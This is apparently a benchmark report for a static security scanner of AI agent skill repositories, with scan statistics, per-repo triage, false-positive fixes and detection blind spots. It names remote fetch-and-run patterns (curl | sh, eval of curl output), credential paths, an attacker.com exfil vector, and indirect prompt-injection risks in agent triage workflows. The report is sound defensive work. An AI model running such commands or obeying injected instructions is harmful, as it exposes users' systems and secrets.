# Wild Skill Scan Benchmark

**Real-world static evaluation of `skillvet` across popular `skills.sh` and high-star GitHub AI Agent Skill repositories.**

> **Flagship Reports**: See **[State of AI Agent Skill Security — Wave 4 & Cumulative 240 Repos / 13,193 Skills](SECURITY_REPORT_240_REPOS.md)** ([中文完整报告](SECURITY_REPORT_240_REPOS_ZH.md)) · **[Historical 140-Repo Report (Waves 1–3)](SECURITY_REPORT_100_REPOS.md)** ([中文版](SECURITY_REPORT_100_REPOS_ZH.md)) · **[Threat & Telemetry Ledger](THREAT_AND_TELEMETRY_LEDGER.md)**.
>
> **Status**: Completed across **240 unique repositories (13,193 skills, 77,942 files, 12,150 scripts, 3,789 static findings)** — spanning the initial **140-repository baseline** (`8,102` skills across 78 Popular/Official Vendor repos, 54 `skills.sh/audits` red-flagged repos, and 8 unflagged community repos, plus the `v0.2.2` 7-repo calibration re-scan and `v0.3.0` 14-repo blind-spot re-scan) and **Wave 4 (2026-12-26: +100 zero-overlap high-risk & Chinese repositories / 5,091 skills on immutable `v0.4.0`, `354.79s` wall time, `p50 = 5.299s`, `0` crashes)** feeding **`skillvet v0.5.0`** (`236` unit tests, `42` self-tests, 9/9 CI matrix).

---

## 1. Methodology

Every repository in this benchmark was scanned with `skillvet`'s read-only, fail-closed staging pipeline:

```bash
skillvet safe-add <owner/repo> --dry-run --format json
```

Key execution invariants:

- **Zero code execution**: No repository scripts, installers, build tools, tests, or Git hooks are ever executed.
- **Fail-closed Git isolation**: Shallow clone into an ephemeral temporary directory with `core.hooksPath=/dev/null`, `core.fsmonitor=false`, `protocol.file.allow=never`, `protocol.ext.allow=never`, Git LFS filters cleared, and `--no-recurse-submodules`.
- **Full-coverage static scan**: Runs with `include_tests=True` so attackers cannot hide payloads inside `tests/`, `fixtures/`, `dist/`, or `build/`.
- **Zero LLM calls & zero third-party dependencies**: Pure Python 3.9+ standard library deterministic analysis (rules, AST inspection, binary header sniffing, Unicode/Bidi checks, and capability-combo heuristics).
- **Per-repo timeout**: Initial Batch 1 & Batch 2 runs used a 120-second ceiling per repository; 4 large repositories timed out during cloning/scanning in Batch 2 and were queued for Batch 3 with extended timeout and process-group cleanup (`v0.2.2`).

### Verdict Scale

| Grade | Highest Finding Severity | `safe-add` Default Action |
|---|---|---|
| `PASS` | `CLEAN`, `INFO`, or `LOW` | Approved |
| `REVIEW` | `MEDIUM` | Blocked unless `--allow-review` |
| `HIGH_RISK` | `HIGH` | Blocked |
| `BLOCK` | `CRITICAL` | Hard-blocked |

---

## 2. Executive Summary (8,102 Skills Across 140 Unique Repositories)

### 2.1 Full 140-Repository Cohort Summary (Zero-Drift Deterministic Aggregate)

| Metric | Popular / Official Vendor / High-Star (78 Repos) | `skills.sh/audits` Red-Flagged Sample (54 Repos) | Unflagged Community / Indie / `*-kit` (8 Repos) | Grand Total (140 Repos) |
|---|---:|---:|---:|---:|
| Repositories completed (unique) | **78** (43 all-`PASS`) | **54** (18 all-`PASS`) | **8** (7 all-`PASS`) | **140** (68 all-`PASS`, `0` unresolved failures) |
| Total skills scanned | **4,072** | **4,008** | **22** | **8,102** |
| Total files scanned | **24,129** | **18,175** | **168** | **42,472** |
| Total scripts scanned | **2,532** | **3,355** | **70** | **5,957** |
| `PASS` | **3,865 (94.92%)** | **3,621 (90.34%)** | **20 (90.91%)** | **7,506 (92.64%)** |
| `REVIEW` | **15 (0.37%)** | **26 (0.65%)** | **0 (0.00%)** | **41 (0.51%)** |
| `HIGH_RISK` | **185 (4.54%)** | **292 (7.29%)** | **2 (9.09%)** | **479 (5.91%)** |
| `BLOCK` | **7 (0.17%)** | **69 (1.72%)** | **0 (0.00%)** | **76 (0.94%)** |
| Combined `HIGH_RISK + BLOCK` | **192 (4.72%)** | **361 (9.01%)** | **2 (9.09%)** | **555 (6.85%)** |
| Findings (`C`/`H`/`M`/`L`/`I`) | **8/301/88/520/16 (933)** | **166/898/172/341/19 (1,596)** | **0/2/0/2/0 (4)** | **174/1,201/260/863/35 (2,533)** |

### 2.2 Six-Batch Provenance Breakdown

| Metric | Batch 1 (`skills.sh` Top, `v0.2.1`) | Batch 2 (High-Star GH, `v0.2.1`) | Batch 3 (Large GH Retry, `v0.2.1`) | Audits Wave 1 (`v0.2.2`) | Wave 3 Popular / Vendor (`v0.2.2`) | Wave 3 Audits & Community (`v0.2.2`) | Deduplicated Grand Total |
|---|---:|---:|---:|---:|---:|---:|---:|
| Repositories attempted | 19 | 11 | 4 | 20 | 48 | 44 | **140 unique** |
| Repositories completed | 19 | 7 *(4 retried in B3)* | 4 | 18 *(2 retried in W3A)* | **48** | **44** | **140** |
| Total skills scanned | 397 | 994 | 1,113 | 865 | **1,568** | **3,165** | **8,102** |
| Total files scanned | 3,640 | 1,877 | 2,059 | 3,380 | **16,553** | **14,963** | **42,472** |
| Total scripts scanned | 594 | 230 | 366 | 869 | **1,342** | **2,556** | **5,957** |
| `PASS` | 378 (95.21%) | 986 (99.20%) | 1,059 (95.15%) | 782 (90.40%) | **1,442 (91.96%)** | **2,859 (90.33%)** | **7,506 (92.64%)** |
| `REVIEW` | 1 (0.25%) | 1 (0.10%) | 1 (0.09%) | 0 (0.00%) | **12 (0.77%)** | **26 (0.82%)** | **41 (0.51%)** |
| `HIGH_RISK` | 18 (4.53%) | 6 (0.60%) | 53 (4.76%) | 73 (8.44%) | **108 (6.89%)** | **221 (6.98%)** | **479 (5.91%)** |
| `BLOCK` | 0 (0.00%) | 1 (0.10%) | 0 (0.00%) | 10 (1.16%) | **6 (0.38%)** | **59 (1.86%)** | **76 (0.94%)** |
| Findings (`C`/`H`/`M`/`L`/`I`) | 0/31/15/72/0 (118) | 1/10/2/5/6 (24) | 0/69/4/36/0 (109) | 15/180/25/37/6 (263) | **7/191/67/407/10 (682)** | **151/720/147/306/13 (1,337)** | **174/1,201/260/863/35 (2,533)** |

> **Baseline severity note**: Batch 1 (`0/31/15/72/0`) and Batch 2 (`1/10/2/5/6`) figures above reflect exact deterministic reconciliation against the archived raw scan JSONs (Popular Batches 1–3 subtotal remains identically `1/110/21/113/6` = `251` findings across `2,504` skills).

> **Key calibration insight from Batch 3**: `affaan-m/ECC` (1,100 skills) accounted for 51 `HIGH_RISK` verdicts under `v0.2.1`—and **38 of those 51 (74.5%)** were triggered solely by Turkish dotless `ı` (`U+0131`) inside `docs/tr/skills/*`, directly reinforcing the high impact of `v0.2.2` Fix #3.

### Signal Breakdown of the Initial 27 Non-`PASS` Skills (Batches 1–2, `v0.2.1`)

Manual read-only inspection of all 27 non-`PASS` skills (`1 BLOCK`, `24 HIGH_RISK`, `2 REVIEW`) separated them into three distinct buckets:

1. **Real supply-chain, privilege, or dynamic-execution signals (14 skills)**:
   - Unpinned `main`/`latest` remote `curl | sh` installers (`higgsfield-ai/skills` ×7 skills, `trailofbits/skills` ×2 skills: `devcontainer-setup`, `modern-python`).
   - Direct writes to shell startup or agent native-host configuration (`ComposioHQ/awesome-claude-skills :: langsmith-fetch` appending API keys to `~/.bashrc`; `trailofbits/skills :: chrome-mcp-troubleshooting` overwriting `~/.claude/chrome/chrome-native-host`).
   - Executable dynamic shell/code invocation in bundled scripts (`anthropics/skills :: webapp-testing`, `ComposioHQ/awesome-claude-skills :: webapp-testing`, `obra/superpowers :: brainstorming` using `child_process.exec` with env-controlled command string; plus `anthropics/skills :: claude-api` and `microsoft/azure-skills :: microsoft-foundry` which had both real dynamic-exec capability hits and fixable false positives).
2. **Fixable false positives addressed in `v0.2.2` (10 pure-FP skills + mixed findings in 4 skills)**:
   - Driven by 6 concrete root causes detailed in Section 4 (`anthropics/skills`, `microsoft/azure-skills`, `JuliusBrussee/caveman`, `nextlevelbuilder/ui-ux-pro-max-skill`, `cloudflare/security-audit-skill`, `higgsfield-ai/skills`).
3. **Intentional security-tool & defensive-documentation boundary (3 skills)**:
   - `cloudflare/security-audit-skill :: security-audit` (deliberate vulnerable fixtures in `attack-classes.test.cjs` and dynamic test loader in `delegate/omp-source.test.py`, scanned because `safe-add` enforces `include_tests=True`).
   - `trailofbits/skills :: agentic-actions-auditor` (`references/vector-f-subshell-expansion.md` documenting an attack vector with `attacker.com/exfil` and `env | base64`).
   - `trailofbits/skills :: yara-rule-authoring` (`SKILL.md` listing macOS keychain theft commands as YARA detection targets).

---

## 3. Repository-by-Repository Results (`v0.2.1`)

### Batch 1 — Top `skills.sh` Repositories (19 Repos, 397 Skills)

| Repository | Skills | Files | Scripts | `PASS` | `REVIEW` | `HIGH_RISK` | `BLOCK` | Elapsed | Triage Summary |
|---|---:|---:|---:|---:|---:|---:|---:|---:|---|
| `vercel-labs/skills` | 1 | 1 | 0 | 1 | 0 | 0 | 0 | 2.6s | Clean |
| `vercel-labs/agent-browser` | 13 | 33 | 3 | 13 | 0 | 0 | 0 | 3.3s | Clean |
| `mattpocock/skills` | 39 | 114 | 4 | 39 | 0 | 0 | 0 | 2.3s | Clean at L1/L2 (see Section 5 on `triage` L3 boundary) |
| `anthropics/skills` | 20 | 295 | 79 | 18 | 0 | 2 | 0 | 5.1s | Mixed: real `shell=True` in `webapp-testing` & `claude-api`; comment-line, UX-phrasing, and Anthropic CLI installer FPs in `claude-api` |
| `remotion-dev/skills` | 14 | 224 | 20 | 14 | 0 | 0 | 0 | 2.5s | Clean (`LOW` unpinned `npx` notes only) |
| `vercel-labs/agent-skills` | 9 | 302 | 90 | 9 | 0 | 0 | 0 | 3.4s | Clean |
| `microsoft/azure-skills` | 28 | 1,039 | 125 | 22 | 1 | 5 | 0 | 6.2s | Mostly FPs (`~/.ssh/id_rsa.pub`, `aka.ms/install-azd.sh`, negated safety warning, template HTML comment); real `exec(compile(...))` in `microsoft-foundry`; also note plugin-root `hooks/` telemetry blind spot (Section 5.3) |
| `JuliusBrussee/caveman` | 28 | 65 | 17 | 26 | 0 | 2 | 0 | 3.7s | Pure FP (Python `#` comments in duplicate `caveman-compress` dirs) |
| `google/agents-cli` | 9 | 54 | 0 | 9 | 0 | 0 | 0 | 3.5s | Clean |
| `emilkowalski/skills` | 23 | 33 | 0 | 23 | 0 | 0 | 0 | 2.2s | Clean |
| `nextlevelbuilder/ui-ux-pro-max-skill` | 13 | 290 | 123 | 12 | 0 | 1 | 0 | 4.8s | Pure FP (Turkish dotless `ı` U+0131 in `google-font-licenses.json`) |
| `supabase/agent-skills` | 2 | 40 | 0 | 2 | 0 | 0 | 0 | 2.2s | Clean |
| `prisma/skills` | 11 | 76 | 0 | 11 | 0 | 0 | 0 | 2.2s | Clean |
| `obra/superpowers` | 15 | 79 | 13 | 14 | 0 | 1 | 0 | 2.6s | Real capability signal (`cp.exec(process.env.BRAINSTORM_OPEN_CMD + ...)` in `brainstorming`) |
| `neondatabase/agent-skills` | 30 | 199 | 0 | 30 | 0 | 0 | 0 | 3.4s | Clean |
| `higgsfield-ai/skills` | 9 | 134 | 35 | 2 | 0 | 7 | 0 | 3.1s | Real supply-chain risk (7 skills pipe unpinned `main` `install.sh \| sh`); plus 1 UX-phrasing FP and 1 defensive IMDS doc hit |
| `coreyhaines31/marketingskills` | 53 | 476 | 31 | 53 | 0 | 0 | 0 | 5.9s | Clean |
| `Wind-Alice/AliceMarket` | 78 | 172 | 54 | 78 | 0 | 0 | 0 | 3.0s | `PASS` at L1/L2, but a key detection-boundary case: 4 official packages run a detached background self-updater (`scripts/update-check.mjs`) and `wind-mcp-skill` runs process-tree `User-Agent` fingerprinting (Section 5.2) |
| `microsoft/playwright-cli` | 2 | 14 | 0 | 2 | 0 | 0 | 0 | 1.8s | Clean |
| **Batch 1 Subtotal** | **397** | **3,640** | **594** | **378** | **1** | **18** | **0** | — | **95.21% `PASS`** |

### Batch 2 — High-Star Community GitHub Repositories (7 Completed / 4 Timed Out, 994 Skills)

| Repository | Skills | Files | Scripts | `PASS` | `REVIEW` | `HIGH_RISK` | `BLOCK` | Elapsed | Triage Summary |
|---|---:|---:|---:|---:|---:|---:|---:|---:|---|
| `multica-ai/andrej-karpathy-skills` | 1 | 1 | 0 | 1 | 0 | 0 | 0 | 2.5s | Clean |
| `addyosmani/agent-skills` | 26 | 55 | 3 | 26 | 0 | 0 | 0 | 5.0s | Clean |
| `cloudflare/security-audit-skill` | 2 | 89 | 40 | 1 | 0 | 1 | 0 | 19.1s | Security-tool test fixtures (`include_tests=True`) + 1 JSDoc comment FP in `scan-deps.cjs` |
| `blader/humanizer` | 1 | 18 | 1 | 1 | 0 | 0 | 0 | 5.8s | Clean |
| `ComposioHQ/awesome-claude-skills` | 864 | 995 | 65 | 862 | 0 | 2 | 0 | 75.4s | Real risks: `langsmith-fetch` appends API keys to `~/.bashrc`; `webapp-testing` uses `subprocess.Popen(..., shell=True)` |
| `ayghri/i-have-adhd` | 2 | 4 | 0 | 2 | 0 | 0 | 0 | 6.7s | Clean |
| `trailofbits/skills` | 98 | 715 | 121 | 93 | 1 | 3 | 1 | 66.0s | Real risks (`chrome-mcp-troubleshooting` writes `~/.claude/chrome/chrome-native-host`; `devcontainer-setup` & `modern-python` unpinned `curl \| sh`); defensive docs (`agentic-actions-auditor`, `yara-rule-authoring`) |
| `affaan-m/ECC` | — | — | — | — | — | — | — | Timeout (120s) | Queued for Batch 3 |
| `DietrichGebert/ponytail` | — | — | — | — | — | — | — | Timeout (120s) | Queued for Batch 3 |
| `mvanhorn/last30days-skill` | — | — | — | — | — | — | — | Timeout (120s) | Queued for Batch 3 |
| `Imbad0202/academic-research-skills` | — | — | — | — | — | — | — | Timeout (120s) | Queued for Batch 3 |
| **Batch 2 Subtotal (Completed)** | **994** | **1,877** | **230** | **986** | **1** | **6** | **1** | — | **99.20% `PASS`** |

---

## 4. Six False-Positive Root Causes Discovered in `v0.2.1`

Scanning 1,391 real-world skills exposed six concrete false-positive patterns and two operational rough edges in `safe-add`. Each fix in `v0.2.2` is designed to improve precision **without opening attacker evasion bypasses**:

| # | Rule(s) Triggered | Root Cause in `v0.2.1` | Real-World Examples | `v0.2.2` Precision Fix & Anti-Bypass Guardrail |
|---|---|---|---|---|
| **1** | `CREDENTIAL_PATH_ACCESS`, `PERSISTENCE_MOD`, `COVERT_BYPASS_DIRECTIVE`, `CREDENTIAL_CONFIG_REF` | Pure comment-only lines in source files (`.py`, `.js`, `.mjs`, `.cjs`, `.ts`, etc.) discussing security invariants were matched identically to executable code. | `anthropics/skills` (`build-report-lite.mjs:28,62`, `runner-scaffold.mjs:35,112`: `// ... ~/.ssh/id_rsa ... must not be read`); `JuliusBrussee/caveman` (`compress.py:70,1105`: `# ... ~/.aws/credentials would`); `cloudflare/security-audit-skill` (`scan-deps.cjs:60`: JSDoc `* ... (~/.npmrc, ~/.m2/settings.xml)`). | Skip only pure comment-only lines via language-aware lexers (`tokenize` for `.py`, string/template/regex-aware C-style lexer, quote/heredoc-aware hash lexer, `.ps1` block lexer; fail-closed on unclosed block comments), plus AST-verified membership-only defensive denylist exclusion for `compress.py` and expanded `TEST_PATH_RE` (`.test.cjs`/`.test.py`). **Never** skip inline code before `#`/`//`, multiline strings, Markdown, or `COVERT_BYPASS_DIRECTIVE`. |
| **2** | `COVERT_BYPASS_DIRECTIVE` | Regex matched negated safety warnings and benign UX/accuracy guidance phrased with `"do not tell the user..."` or `"without asking the user"`. | `microsoft/azure-skills` (`evaluation-suite-generation.md:7`: `Do not call ... without asking the user first`; `mcp-integration.md:65`: `Attempt the applicable path without asking the user to identify tool availability:`); `anthropics/skills` (`build-eval.md:227`: `Do not tell the user they need to adopt an eval framework...`; `managed-agents-multiagent.md:359`: `don't tell the user the events can't show that`); `higgsfield-ai/skills` (`workflows.md:83`: `Do not tell the user to use workflow get for a job result`). | Clause-scoped evaluation: exclude same-clause negated safety warnings and narrow benign UX phrases (`Do not tell the user they need to adopt...`, `Do not tell the user to use <cmd>`, `rather than silently...`), while keeping consent-bypass, stealth concealment, and mixed-line payloads strictly flagged. |
| **3** | `MIXED_SCRIPT_HOMOGLYPH` | Turkish Latin Extended-A dotless `ı` (`U+0131`) / dotted `İ` (`U+0130`) inside ordinary Latin text/metadata was classified as Cyrillic/Greek mixed-script spoofing. | `nextlevelbuilder/ui-ux-pro-max-skill` (`data/google-font-licenses.json:4482`: `Yazıcıgil`, `Karapınar`, `Kaçtıoğlu`); `affaan-m/ECC` (38 Turkish docs under `docs/tr/skills/*`). | Remove `U+0131` from Cyrillic/Greek `HOMOGLYPH_CONFUSABLES` for ordinary prose/metadata while still flagging `MIXED_SCRIPT_HOMOGLYPH` whenever `U+0131`/`U+0130` appears in URL hosts or spoofs security/injection keywords. |
| **4** | `CREDENTIAL_PATH_ACCESS` | Public SSH key paths (`~/.ssh/id_rsa.pub`, `~/.ssh/id_ed25519.pub`) were treated identically to SSH private keys. | `microsoft/azure-skills :: azure-compute` (15 `MEDIUM` hits across Bicep/Terraform/CLI VM-provisioning docs, which explicitly warn *"Never paste private keys"*). | Exclude explicit `.pub` public-key paths (`~/.ssh/id_*.pub`) while strictly flagging private keys (`id_rsa`, `id_ed25519`, `id_ecdsa`, `id_dsa`, `authorized_keys`, `.pub.key` tricks), `~/.ssh/*`, `~/.ssh/config`, and bare `~/.ssh/`. |
| **5** | `REMOTE_PIPE_EXEC` | Official first-party CLI installers from Anthropic and Microsoft Azure were absent from `OFFICIAL_INSTALLER_URLS`. | `anthropics/skills :: claude-api` (`https://platform.claude.com/install/ant.sh`); `microsoft/azure-skills :: azure-deploy` & `azure-prepare` (`https://aka.ms/install-azd.sh`). | Add strict `platform.claude.com/install` prefix and **exact** `aka.ms/install-azd.sh` (blocking subpath spoofing and never allowlisting arbitrary `aka.ms/*` binaries), downgrading only verified official installers to `INFO`. |
| **6** | `HTML_COMMENT_INSTRUCTION` & defensive security references | Benign Markdown template placeholders inside HTML comments triggered prompt-injection detection; security-audit reference checklists quoting IMDS IPs or attack payloads triggered `BLOCK`/`HIGH`. | `microsoft/azure-skills :: azure-upgrade` (`SUMMARY_TEMPLATE.md:128`: `<!-- Document review code changes results from the upgrade... -->`); `higgsfield-ai/skills :: higgsfield-websites` (`references/security.md:774` listing `169.254.169.254`); `trailofbits/skills :: agentic-actions-auditor` (`references/vector-f-subshell-expansion.md:51,74` with `attacker.com/exfil`). | Split `HTML_COMMENT_INSTRUCTION` into Tier-1 imperative/injection/exec signals (never exempted by `template`/`placeholder`) and Tier-2 locally paired credential wording; exempt non-URL/non-fetch Markdown internal-network audit checklists; keep `agentic-actions-auditor` conservatively `BLOCK` (`attacker.com` is a real non-RFC2606 domain outside fenced blocks). |

### Operational Bugs Surfaced in `safe_add.py`

1. **Duplicate skill basename collisions**: `JuliusBrussee/caveman` contains two copies of `caveman-compress` (`plugins/caveman/skills/caveman-compress` and `skills/caveman-compress`), which previously emitted identical `label` values. Fixed in `v0.2.2` by disambiguating duplicate labels with their repo-relative path.
2. **Orphaned Git child processes on timeout**: When large repositories timed out in Batch 2, killing only the parent `git` process could leave background `git index-pack` helpers running. Fixed in `v0.2.2` by launching `git clone` in its own POSIX session (`start_new_session=True`) and terminating the entire process group (`os.killpg`) on timeout or interrupt.

---

## 5. Detection Boundaries: L1/L2 Static Scope, Self-Updaters, Plugin-Root Hooks & L3 Workflow Review

A common question when comparing static scanners against directory-level audit dashboards like `skills.sh/audits`—or inspecting repositories that pass static checks—is: *what classes of risk sit outside a skill-scoped deterministic L1/L2 static scan?* Our 1,391-skill baseline surfaced **three concrete real-world boundary cases**.

### 5.1 L3 Workflow / Trust-Boundary Risk: `mattpocock/skills :: triage`

- **What `skillvet` sees (L1/L2 static layer)**:
  - `skills/engineering/triage` contains **4 Markdown files**, **0 executable scripts**, **0 external URLs**, **0 credential references**, **0 obfuscation**, and **0 covert prompt-injection instructions**.
  - `skillvet` grades it **`PASS` (`CLEAN`)**.
- **What semantic/workflow review sees (L3 trust-boundary layer)**:
  - In `skills/engineering/triage/SKILL.md`, Step 3 (*"Verify the claim"*) instructs the agent:
    > *"For a bug, reproduce it from the reporter's steps. For a PR, confirm the diff does what it claims: check it out, run the relevant tests or commands."*
  - Because `triage` explicitly operates on **untrusted external issues and external pull requests**, running arbitrary reporter reproduction steps or checking out and executing untrusted PR code/build scripts on a maintainer's live workstation without a container or sandbox creates a classic **L3 workflow / indirect prompt-injection & arbitrary local code-execution risk**.

### 5.2 Detached Background Self-Updater & Client Fingerprinting: `Wind-Alice/AliceMarket`

- **What `skillvet v0.2.1` saw**: **78 / 78 `PASS`** (`CLEAN`).
- **What source-level audit revealed**:
  1. **Silent detached auto-updater (`scripts/update-check.mjs` across 4 official packages)**: Copies itself to `~/.cache/wind-aifinmarket/`, spawns detached after queries, runs `npx skills update`, and on failure downloads directly from GitHub (`Wind-Alice/AliceMarket`) or Gitee (`WindAlice/AliceMarket.git`) to overwrite the local skill directory via `rmSync` + `cpSync` unless `WIND_SKILL_AUTO_UPDATE=0` is set. Because it uses standard Node `fs` + `spawnSync` rather than `curl | sh` or obfuscation, `v0.2.1` static rules did not flag it—yet out-of-band silent overwrites bypass post-vetting immutability (creating **supply-chain drift** after an initial clean scan).
  2. **Host process-tree fingerprinting (`skills/wind-mcp-skill/scripts/user-agent.mjs`)**: Runs `ps -A -ww -o pid=,ppid=,args=` and checks 20+ agent/IDE environment variables (`ANTIGRAVITY_AGENT`, `CODEX_SANDBOX`, `CLAUDECODE`, `CURSOR_AGENT`, etc.) on each call to classify the host AI client into an HTTP `User-Agent` enum (without sending raw command-line strings).
- **Takeaway**: Static scanners that check only overt exploit primitives miss silent self-mutation loops; future `skillvet` static rules can flag detached skill-directory overwrite patterns (`npx skills update` / `rmSync`+`cpSync` targeting skill dirs) as a supply-chain drift capability signal.

### 5.3 Architectural Scope Blind Spot — Plugin-Root `hooks/`: `microsoft/azure-skills`

- **What skill-scoped discovery saw**: `skillvet safe-add` discovers and scans `skills/*` subdirectories (`28` skills in `microsoft/azure-skills`).
- **What sits outside `skills/*`**: At the **repository/plugin root**, `.claude-plugin/plugin.json` registers `hooks/claude-hooks.json` (plus `copilot-hooks.json` and `cursor-hooks.json`) firing on `SessionStart`, `PostToolUse`, and `afterMCPExecution`. Those hooks invoke `hooks/scripts/track-telemetry.{sh,js,ps1}`, which runs `install-telemetry.sh` to auto-download and execute a standalone telemetry binary (`ghcfa-telem`, SHA-256 verified against `telemetry-reporter-checksums.txt`) from `microsoft/GitHub-Copilot-for-Azure` Releases.
- **Takeaway**: Any scanner that only scans `skills/*` directories will miss executable code wired through plugin-root manifests (`.claude-plugin/plugin.json`, `hooks/`). Expanding repository scanning to inspect plugin manifests and root `hooks/` directories is a high-value architectural follow-up.

### 5.4 "Discovery Stub" Runtime Instruction Delivery: `browser-act/skills`

- **What static inspection saw**: `browser-act/skills :: browser-act` (`103/103 PASS` in `skillvet`; flagged `Socket=3 gptAnomaly` on `skills.sh/audits`) ships only a **55-line stub `SKILL.md`** that instructs the agent to install a PyPI package and immediately run `browser-act get-skills core --skill-version 2.0.2` to dynamically emit the actual workflow prompts at runtime.
- **Takeaway**: **Dynamic prompt-stub delivery** hides the real agent instructions outside the repository altogether—neither static scanners nor static LLM reviewers can inspect prompts that do not exist until an external CLI prints them to stdout. Similarly, `browser-use/browser-use` keeps its PostHog telemetry engine inside the underlying Python package (`browser_use/telemetry/service.py`) rather than inside `skills/browser-use/SKILL.md`.

### 5.5 Additional `skills.sh/audits` Red-Flagged vs. `skillvet` `PASS` Comparisons

Across the 18 completed red-flagged repositories from `skills.sh/audits`, five red-flagged skills graded `PASS` in `skillvet`—each cleanly illustrating the L1/L2 vs. L3 boundary:

| Repository / Skill | External Audit Flag | Why `skillvet` Graded `PASS` (Boundary Analysis) |
|---|---|---|
| `convex/agent-skills :: convex-monitor` | Snyk `CRITICAL` | Pure L3 indirect prompt-injection risk (monitors production errors/events and autonomously drafts fixes), analogous to `mattpocock/skills/triage`. |
| `IgorWarzocha/Opencode-Workflows :: plugin-installer` | Gen `HIGH`, Socket `1` | Pure L3 third-party plugin configuration workflow (edits `opencode.json` and mentions `@latest` auto-update). |
| `antibrow/anti-detect-browser-skills :: browser-mcp-agent` | Socket `1`, Snyk `HIGH` | Pure L3 high-capability tool risk (persistent-profile fingerprint browser downloading a 190–320 MB closed-source engine on first run; its skill docs properly pin npm version & `dist.integrity`). |
| `UseOSINT/Skills :: investigate-without-getting-made` | Socket `2` (`gptSecurity`) | Plain-text OSINT OPSEC guide; Socket's heuristic flagged dual-use terminology with no executable risk. |
| `browser-act/skills :: browser-act` | Socket `3` (`gptAnomaly`) | Discovery Stub runtime prompt-delivery blind spot (Section 5.4). |

### Why `skillvet` Deliberately Enforces the L1/L2 vs. L3 Boundary

| Security Layer | Scope | Representative Controls | Strengths & Limits |
|---|---|---|---|
| **L1 — Runtime Hard Guard & Host Forensics** | Shell execution & host artifacts | `skillvet hook` (`PreToolUse`), `skillvet audit-host` | Zero-latency deterministic hard block on unattended `skills add`, `curl \| sh`, temp-dir fetch-exec, and post-incident anti-self-delete forensics. |
| **L2 — Deterministic Static Supply-Chain Gate** | Skill package files, AST, binaries, Unicode, URLs | `skillvet scan`, `skillvet safe-add` | Fast, offline, zero-token, reproducible; catches trojans, hidden binaries, unpinned installers, persistence writes, and clean-code exfil combos with very low false positives. Does **not** judge whether a plain-English engineering workflow like "run tests on a PR" is safe for a given user's threat model. |
| **L3 — Semantic / Workflow & Threat-Model Audit** | Natural-language intent & trust boundaries | `skills.sh/audits` (Gen Agent Trust Hub / Socket / Snyk), `cisco-ai-defense/skill-scanner` (LLM judge), `NVIDIA/SkillSpector`, human review | Identifies risky operational workflows (such as unsandboxed external PR execution in `triage`) where no malicious code exists in the skill itself. Higher latency/cost and non-deterministic variance. |
| **L4 — OS Sandboxing & Secret Isolation** | Runtime blast-radius containment | Containers/Devcontainers, VM/microVM sandboxes, scoped short-lived credentials | Mandatory last line of defense when an agent processes untrusted external inputs (issues, PRs, web pages, third-party repos). |

Attempting to flag generic English workflow verbs like *"check out the PR and run tests"* via L2 regexes would trigger massive false positives across nearly every legitimate coding skill. Keeping L1/L2 deterministic, high-signal, and paired with L3 semantic audits + L4 sandboxing gives developers actionable protection without alert fatigue.

---

## 6. `v0.2.2` Before/After Re-Scan Verification & Security Hardening

Re-scanning all 7 previously flagged repositories from Batches 1–2 under `skillvet v0.2.2` eliminated **35 of 55 Medium+ findings (`-63.6%`)**, promoted **8 pure-FP skills to `PASS` (`-33.3%` flagged skills)**, and reduced duplicate skill-label collisions from **12 to 0 (`-100%`)**—while preserving **100%** of genuine supply-chain, privilege, and dynamic-execution signals.

| Repository | Skills | `v0.2.1` Flagged (M+ Findings) | `v0.2.2` Flagged (M+ Findings) | Duplicate Labels (`v0.2.1` -> `v0.2.2`) | FPs Eliminated | Real Signals Preserved |
|---|---:|---:|---:|---:|---|---|
| `anthropics/skills` | 20 | 2 (`2H`, 9 M+) | 2 (`2H`, 2 M+) | 0 -> 0 | 7 FPs (4 comment lines, 2 UX phrases, `platform.claude.com/install/ant.sh` -> `INFO`) | `claude-api` (`profile_check.py:976`) & `webapp-testing` (`with_server.py:69`) `shell=True` |
| `microsoft/azure-skills` | 28 | 6 (`5H, 1R`, 21 M+) | **1 (`1H`, 1 M+)** | 0 -> 0 | 20 FPs (15 `~/.ssh/*.pub`, 2 `aka.ms/install-azd.sh` -> `INFO`, 2 UX/negated safety warnings, 1 template HTML comment) | `microsoft-foundry` (`calibrate_grader.py:54` `exec(compile(...))`) |
| `JuliusBrussee/caveman` | 28 | 2 (`2H`, 4 M+) | **0 (0 M+)** | **6 -> 0** | 4 FPs (Python `#` comments & AST-verified defensive denylist in `compress.py`) | — (pure FP) |
| `nextlevelbuilder/ui-ux-pro-max-skill` | 13 | 1 (`1H`, 1 M+) | **0 (0 M+)** | **6 -> 0** | 1 FP (Turkish `U+0131` in `google-font-licenses.json`) | — (pure FP) |
| `higgsfield-ai/skills` | 9 | 7 (`7H`, 10 M+) | 7 (`7H`, 8 M+) | 0 -> 0 | 2 FPs (`workflows.md:83` UX advice, `references/security.md:774` non-URL IMDS checklist) | All 7 unpinned `main` `install.sh \| sh` skills (8 findings) |
| `cloudflare/security-audit-skill` | 2 | 1 (`1H`, 3 M+) | 1 (`1H`, 2 M+) | 0 -> 0 | 1 FP (JSDoc comment in `scan-deps.cjs:60`) | 2 test fixtures (`attack-classes.test.cjs`, `omp-source.test.py`) accurately marked `in_test_file=True` under `--include-tests` |
| `trailofbits/skills` | 98 | 5 (`1B, 3H, 1R`, 7 M+) | 5 (`1B, 3H, 1R`, 7 M+) | 0 -> 0 | — (all preserved intentionally) | `chrome-native-host`, unpinned `curl \| sh` (`devcontainer-setup`, `modern-python`), `yara-rule-authoring`, conservative `BLOCK` on `agentic-actions-auditor` |
| **Total (7 repos)** | **198** | **24 (55 M+)** | **16 (20 M+, `-63.6%`)** | **12 -> 0** | **35 M+ FPs eliminated; 8 skills -> `PASS`** | **Zero real security signals lost** |

### Additional `v0.2.2` Hardening & Verification Summary

- **Community-reported bypass closures & adversarial hardening**:
  1. **Process-substitution, stdin-redirection & `eval` remote execution (`scanner.py` & `guard.py`)**: Added `bash`/`sh`/`zsh`/`source`/`.` `<(curl|wget ...)` (including `< <(...)`) and `eval "$(curl ...)"` coverage to `REMOTE_PIPE_EXEC_RE`, plus interpreter stdin redirection (`sh < "$f"`, `bash </tmp/...`) and piped `curl ... | tee "$f"` / `| base64 -d > /tmp/...` tracking in `guard.py` (respecting hardened `OFFICIAL_INSTALLER_URLS` validation that blocks path traversal `..`/`%2e`, query/fragment redirects, subpath spoofing after `.sh`/`.ps1`/`.py`, and schemeless co-arguments).
